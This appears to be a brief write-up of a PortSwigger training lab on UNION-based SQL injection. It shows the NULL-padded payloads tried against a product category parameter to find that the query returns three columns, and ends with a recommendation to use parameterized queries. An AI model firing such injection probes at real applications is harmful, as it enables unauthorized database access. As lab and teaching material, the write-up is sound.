# SQL Injection — UNION Attack: Column Count

## Platform
PortSwigger Web Security Academy

## Difficulty
Practitioner

## Vulnerability
SQL Injection — UNION-based

## Objective
Determine the number of columns returned by the original SQL query.

## Injection Point
Product category parameter

## Test Results

| Payload | Result |
|---|---|
| `' UNION SELECT NULL--` | Internal Server Error |
| `' UNION SELECT NULL,NULL--` | Internal Server Error |
| `' UNION SELECT NULL,NULL,NULL--` | Successful |

## Successful Payload
```sql
' UNION SELECT NULL,NULL,NULL--
```

## Result
Successfully determined that the original query returns 3 columns.

## Learning
- UNION-based SQL injection
- Matching column counts
- NULL values in SQL queries
- Identifying SQL injection points

## Security Recommendation
- Use parameterized SQL queries.
- Avoid constructing SQL queries through string concatenation.
- Handle database errors securely.

## Status
Solved

## Evidence
sql-injection-union-column-count.png

